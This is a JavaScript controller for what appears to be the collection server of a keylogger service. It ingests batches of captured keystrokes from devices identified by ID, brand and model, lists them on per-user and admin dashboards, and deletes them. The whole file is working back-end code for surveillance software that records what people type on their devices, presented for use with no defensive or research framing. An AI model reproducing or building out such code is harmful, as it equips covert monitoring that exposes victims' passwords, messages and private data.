const { Keylogger, formatEntry } = require('../models/Keylogger');

class KeyloggerController {
  // POST /api/v1/keylogger/batch (X-API-Key or Bearer, max 50 entries, 500 KB max payload)
  static ingestBatch(req, res) {
    try {
      if (!req.body || typeof req.body !== 'object' || Array.isArray(req.body)) {
        return res.status(400).json({
          ok: false,
          success: false,
          error: 'JSON object body with "deviceId" and "entries" array is required.'
        });
      }

      const deviceId = (req.body.deviceId || req.body.device_id || req.body.DeviceId || '').trim();
      if (!deviceId) {
        return res.status(400).json({
          ok: false,
          success: false,
          error: '"deviceId" is required.'
        });
      }

      const entries = req.body.entries;
      if (!Array.isArray(entries) || entries.length === 0) {
        return res.status(400).json({
          ok: false,
          success: false,
          error: '"entries" must be a non-empty array.'
        });
      }
      if (entries.length > Keylogger.MAX_BATCH_ENTRIES) {
        return res.status(400).json({
          ok: false,
          success: false,
          error: `Batch limit exceeded: maximum ${Keylogger.MAX_BATCH_ENTRIES} entries per batch (received ${entries.length}).`
        });
      }

      const stored = Keylogger.insertBatch({
        userId: req.user.id,
        apiKeyId: req.apiKey ? req.apiKey.id : null,
        deviceId,
        brand: req.body.brand || req.body.Brand || null,
        model: req.body.model || req.body.Model || null,
        entries
      });

      return res.status(200).json({
        ok: true,
        success: true,
        stored
      });
    } catch (err) {
      // Distinguish validation errors (400) from unexpected SQLite/storage failures (500)
      const isValidation = err && (
        err.message.includes('must include') ||
        err.message.includes('Invalid entry') ||
        err.message.includes('required') ||
        err.message.includes('Batch exceeds')
      );
      if (isValidation) {
        return res.status(400).json({
          ok: false,
          success: false,
          error: err.message
        });
      }
      console.error('[KeyloggerController.ingestBatch] DB write failure:', err);
      return res.status(500).json({
        ok: false,
        success: false,
        error: 'Failed to store keylogger batch: ' + err.message
      });
    }
  }

  // Dashboard: GET /api/v1/keylogger/entries?deviceId=<id>&limit=200
  static listEntries(req, res) {
    try {
      const page = Math.max(1, Number.parseInt(req.query.page, 10) || 1);
      const limit = Math.min(500, Math.max(1, Number.parseInt(req.query.limit, 10) || 200));

      const { rows, total } = Keylogger.query({
        userId: req.user.id,
        query: req.query,
        limit,
        page,
        includeUser: false
      });

      const formatted = rows.map(formatEntry);
      return res.status(200).json({
        success: true,
        data: formatted,
        entries: formatted,
        retentionDays: Keylogger.RETENTION_DAYS,
        pagination: { page, limit, total, totalPages: Math.ceil(total / limit) || 1 }
      });
    } catch (err) {
      console.error('[KeyloggerController.listEntries] Error:', err);
      return res.status(500).json({
        success: false,
        error: 'Failed to retrieve keylogger entries: ' + err.message
      });
    }
  }

  // Delete single entry: DELETE /api/v1/keylogger/entries/:id (or /api/v1/admin/keylogger/entries/:id)
  static deleteEntry(req, res) {
    try {
      const isAdmin = req.user.role === 'admin' || req.user.role === 'super_admin';
      const deleted = Keylogger.deleteById(req.params.id, isAdmin ? null : req.user.id);
      if (!deleted) {
        return res.status(404).json({
          success: false,
          error: 'Keylogger entry not found or access denied.'
        });
      }
      return res.json({
        success: true,
        message: 'Keylogger entry deleted successfully.'
      });
    } catch (err) {
      console.error('[KeyloggerController.deleteEntry] Error:', err);
      return res.status(500).json({
        success: false,
        error: 'Failed to delete keylogger entry: ' + err.message
      });
    }
  }

  // Super Admin list: GET /api/v1/admin/keylogger/entries
  static adminListEntries(req, res) {
    try {
      const page = Math.max(1, Number.parseInt(req.query.page, 10) || 1);
      const limit = Math.min(500, Math.max(1, Number.parseInt(req.query.limit, 10) || 200));
      const { rows, total } = Keylogger.query({
        userId: req.query.userId || null,
        query: req.query,
        limit,
        page,
        includeUser: true
      });

      const formatted = rows.map(formatEntry);
      return res.json({
        success: true,
        data: formatted,
        entries: formatted,
        retentionDays: Keylogger.RETENTION_DAYS,
        pagination: { page, limit, total, totalPages: Math.ceil(total / limit) || 1 }
      });
    } catch (err) {
      console.error('[KeyloggerController.adminListEntries] Error:', err);
      return res.status(500).json({
        success: false,
        error: 'Failed to retrieve admin keylogger entries: ' + err.message
      });
    }
  }

  // Super Admin bulk delete: DELETE /api/v1/admin/keylogger/entries
  static adminDeleteManyEntries(req, res) {
    try {
      const query = { ...req.body, ...req.query };
      const deletedCount = Keylogger.deleteManyAdmin(query);
      return res.json({
        success: true,
        message: `Purged ${deletedCount} keylogger entry(s) permanently.`,
        deletedCount
      });
    } catch (err) {
      console.error('[KeyloggerController.adminDeleteManyEntries] Error:', err);
      return res.status(500).json({
        success: false,
        error: 'Failed to bulk delete keylogger entries: ' + err.message
      });
    }
  }
}

module.exports = KeyloggerController;
